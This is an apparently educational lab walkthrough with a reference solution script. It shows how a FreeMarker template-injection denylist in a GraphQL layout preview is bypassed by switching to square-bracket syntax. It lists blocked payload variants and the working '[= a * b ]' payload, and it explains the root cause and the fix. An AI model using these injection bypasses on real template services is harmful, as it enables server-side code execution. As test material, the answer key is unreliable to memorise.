# Walkthrough: Layout preview: an enum that changes the syntax (GQL-VH-01)

**Engine:** FreeMarker 2.3.34 on Java 21 (worker `api-vh-layout`) · **Account:** `tom.becker` (designer) ·
**API:** GraphQL, `POST http://127.0.0.1:8580/graphql`

The lab page shows two numbers, for example **8506** and **8242**. The goal is a layout preview that shows their
product, 70106452, computed by the server.

| Step | Where | What | Rules met |
|---|---|---|---|
| 1 | GraphQL introspection | `layoutPreview(input: LayoutPreviewInput!)`, and an input enum `LayoutSyntax` the Developers page never mentions | W (unusual way in) |
| 2 | GraphQL | the designer's request rules refuse `${`, `#{`, `<#` and `<@` in every decoded string, 300 characters | L (layered defences) |
| 3 | GraphQL | `syntax: SQUARE_BRACKET` switches FreeMarker to `[= … ]` and `[#…]`, which the rules do not know | Q (quirk to identify) |

## 1. The schema says more than the documentation

Sign in as `tom.becker` and copy the API key from **My account**. The Developers page describes the report builder
API at `/graphql` with introspection on. Ask for the input types, not only the fields:

```bash
export KEY=<your key from /account>
gql() { curl -s http://127.0.0.1:8580/graphql -H "X-API-Key: $KEY" -H 'Content-Type: application/json' -d "$1"; echo; }
gql '{"query":"{ __type(name: \"LayoutPreviewInput\") { inputFields { name defaultValue } } syntax: __type(name: \"LayoutSyntax\") { enumValues { name description } } }"}'
```

```json
{"data":{"__type":{"inputFields":[{"name":"body","defaultValue":null},{"name":"syntax","defaultValue":"STANDARD"},{"name":"customer","defaultValue":null}]},
 "syntax":{"enumValues":[{"name":"STANDARD","description":"Merge fields in braces, as the document designer writes them: {customer.name}."},
 {"name":"SQUARE_BRACKET","description":"Layouts exported from the 2019 document designer, which wrote merge fields as [=customer.name]."}]}}}
```

An ordinary preview fills merge fields in:

```bash
gql '{"query":"query L($b: String!) { layoutPreview(input: {body: $b}) { syntax html } }","variables":{"b":"<p>{customer.name} ({customer.account_number}), {document.title} {document.reference}</p>"}}'
```

```json
{"data":{"layoutPreview":{"syntax":"STANDARD","html":"<div class=\"nf-layout-preview\"><p>Alder &amp; Finch Engineering (KRD-10053), Statement of account DOC-20261203-0001</p></div>"}}}
```

An unknown merge field names the engine:

```json
{"errors":[{"message":"Template error: The following has evaluated to null or missing: ==> nosuch [in template \"document-layout\" at line 1, column 3]","path":["layoutPreview"],"extensions":{"code":"RENDER_FAILED"}}],"data":null}
```

That is FreeMarker's message, and *line 1, column 3* means `{nosuch.field}` became `${nosuch.field}`: the merge
fields are turned into FreeMarker interpolations and the whole layout is rendered as a template.

## 2. The request rules

Everything FreeMarker would evaluate is refused before the layout reaches the document service. The rules read
every string literal of the query after GraphQL has decoded it, and every variable, after NFKC normalisation and
with whitespace removed:

| Layout body | Answer |
|---|---|
| `${8506*8242}` | 403, `X-Firewall-Rule: GQL-LP-1` |
| `<#if 8506*8242 gt 0>x</#if>` | 403, `GQL-LP-3` |
| `$ {8506*8242}` | 403, `GQL-LP-1` (whitespace is removed first) |
| `"\u0024{8506*8242}"` inline in the query | 403, `GQL-LP-1` (the literal is decoded first) |
| `＄{8506*8242}` (fullwidth) | 403, `GQL-LP-1` (NFKC) |
| 301 characters of anything | 403, `GQL-LP-LEN` |
| `[#ftl][= 8506 * 8242 ]` | 200, printed as it is: a header does not switch the default syntax |

```json
{"errors":[{"message":"The request was blocked by the API firewall (rule GQL-LP-1).","extensions":{"code":"REQUEST_BLOCKED","rule":"GQL-LP-1"}}]}
```

## 3. The other syntax

FreeMarker has a second set of delimiters: with the square-bracket interpolation syntax, `[= expression ]` prints
an expression, and with the square-bracket tag syntax, directives are `[#if …]`. The enum value's description says
the 2019 designer wrote merge fields that way. None of `[=`, `[#` or `]` is refused:

```bash
gql '{"query":"query L($b: String!) { layoutPreview(input: {body: $b, syntax: SQUARE_BRACKET}) { syntax html } }","variables":{"b":"<p>[= 8506 * 8242 ]</p>"}}'
```

```json
{"data":{"layoutPreview":{"syntax":"SQUARE_BRACKET","html":"<div class=\"nf-layout-preview\"><p>70106452</p></div>"}}}
```

The preview contains the product, which was in nothing you sent: the lab is solved. (`[= 8506 * 8242 ]` alone
works too; the computed number format avoids `70,106,452`.)

## 4. Why it works

- NexaFlow (`services/web/nexaflow/gql/workspace.py`): `check_document()` screens a request that selects
  `layoutPreview` with `LAYOUT_RULES` (GQL-LP-1 … 4 and the 300-character limit) and nothing else.
  `resolve_layout_preview()` sends the body, the syntax (`square_bracket`) and the customer, document, sender and
  organisation data to `api-vh-layout` as `layout_preview.render`. Both builds share this code.
- The worker (`services/worker-java/src/main/java/com/nexaflow/worker/labs/VhLayoutSyntax.java`, vulnerable region,
  lines 82–108): `renderVulnerable()` replaces `{path}` with `[=path]` or `${path}`, sets
  `SQUARE_BRACKET_INTERPOLATION_SYNTAX` and `SQUARE_BRACKET_TAG_SYNTAX` when the request asks for them, and renders
  the whole body as a template (`new Template("document-layout", source, cfg)`).

The defence was written for one syntax, and the request chooses the syntax. A denylist of one dialect's markers
says nothing about the others, and an input enum is part of the attack surface even when the documentation leaves
it out.

## 5. The fix

The secure region (lines 110–155) uses no template engine for layouts. `renderSecure()` looks up each merge field
(`{customer.name}`, or `[=customer.name]` in a square-bracket layout) in the plain sample data, HTML-encodes the
value and copies everything else unchanged. On the patched build the same request answers:

```json
{"data":{"layoutPreview":{"syntax":"SQUARE_BRACKET","html":"<div class=\"nf-layout-preview\"><p>[= 8506 * 8242 ]</p></div>"}}}
```

and an unknown field is reported as *The layout uses an unknown field: nosuch.field.* Ordinary layouts, in both
syntaxes, look the same as on the vulnerable build. The request rules stay: they are defence in depth, not the fix.

## 6. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580 --operands 8506 8242
```

```python
#!/usr/bin/env python3
"""GQL-VH-01 Layout preview: an enum that changes the syntax. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --operands 4817 2903

--operands are the two numbers the lab page shows (they change at every reset). The report builder API's
layoutPreview fills a layout's {merge.fields} in and renders the whole layout with FreeMarker. The document
designer's request rules read every decoded string of the request and refuse FreeMarker's markers (${, #{, <#,
<@) and anything over 300 characters. Introspection shows the input's syntax enum: SQUARE_BRACKET, for layouts
from the 2019 designer, switches FreeMarker to [=expression] interpolations, which the rules do not know.
Python 3 standard library only. Exit status 0: the server computed the product; 1: a step was blocked (the
patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
LEGIT = "<p>{customer.name} ({customer.account_number}), {document.title} {document.reference}</p>"
INPUT_QUERY = """{ __type(name: "LayoutPreviewInput") { inputFields { name defaultValue type { name kind ofType { name } } } }
  syntax: __type(name: "LayoutSyntax") { enumValues { name description } } }"""


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def preview(nf: NexaFlow, body: str, syntax: str = "STANDARD") -> Response:
    return nf.graphql("query L($b: String!) { layoutPreview(input: {body: $b, syntax: %s}) { syntax html } }" % syntax,
                      {"b": body})


def html_of(r: Response) -> str | None:
    doc = r.json() or {}
    return ((doc.get("data") or {}).get("layoutPreview") or {}).get("html")


def problem(r: Response) -> str:
    doc = r.json() or {}
    errors = doc.get("errors") or [{}]
    return f"{r.status} {r.headers.get('X-Firewall-Rule') or ''} {errors[0].get('message', r.text[:200])}".strip()


def step1_schema(nf: NexaFlow) -> list[str]:
    doc = nf.graphql(INPUT_QUERY).json() or {}
    fields = ((doc.get("data") or {}).get("__type") or {}).get("inputFields") or []
    syntaxes = [v["name"] for v in (((doc.get("data") or {}).get("syntax") or {}).get("enumValues") or [])]
    print(f"[1] LayoutPreviewInput: {[f['name'] for f in fields]}; LayoutSyntax: {syntaxes}")
    if "SQUARE_BRACKET" not in syntaxes:
        raise Blocked("step 1: the layout input has no square-bracket syntax")
    legit = preview(nf, LEGIT)
    if html_of(legit) is None:
        raise Blocked(f"step 1: an ordinary layout preview failed ({problem(legit)})")
    print(f"    layoutPreview {LEGIT!r}\n    -> {html_of(legit)}")
    return syntaxes


def step2_rules(nf: NexaFlow, a: int, b: int) -> None:
    for body in (f"${{{a}*{b}}}", f"<#if {a}*{b} gt 0>x</#if>", f"$ {{{a}*{b}}}", f"[#ftl][= {a} * {b} ]"):
        r = preview(nf, body)
        print(f"[2] standard syntax {body!r}: {html_of(r) if html_of(r) is not None else problem(r)}")
    unknown = preview(nf, "{nosuch.field}")
    print(f"    an unknown merge field: {problem(unknown)}")


def step3_square_brackets(nf: NexaFlow, a: int, b: int) -> int:
    body = f"<p>[= {a} * {b} ]</p>"
    r = preview(nf, body, "SQUARE_BRACKET")
    out = html_of(r)
    print(f"[3] SQUARE_BRACKET {body!r}: {out if out is not None else problem(r)}")
    match = re.search(r"<p>(\d+)</p>", out or "")
    if not match or int(match.group(1)) != a * b:
        raise Blocked(f"step 3: the square-bracket layout was not evaluated ({out if out is not None else problem(r)})")
    return int(match.group(1))


def solve(args) -> int:
    a, b = args.operands
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_schema(nf)
    step2_rules(nf, a, b)
    return step3_square_brackets(nf, a, b)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--operands", nargs=2, type=int, required=True, metavar=("A", "B"),
                        help="the two numbers shown on the lab page")
    parser.add_argument("--user", default="tom.becker")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        value = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the server computed {args.operands[0]} x {args.operands[1]} = {value}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
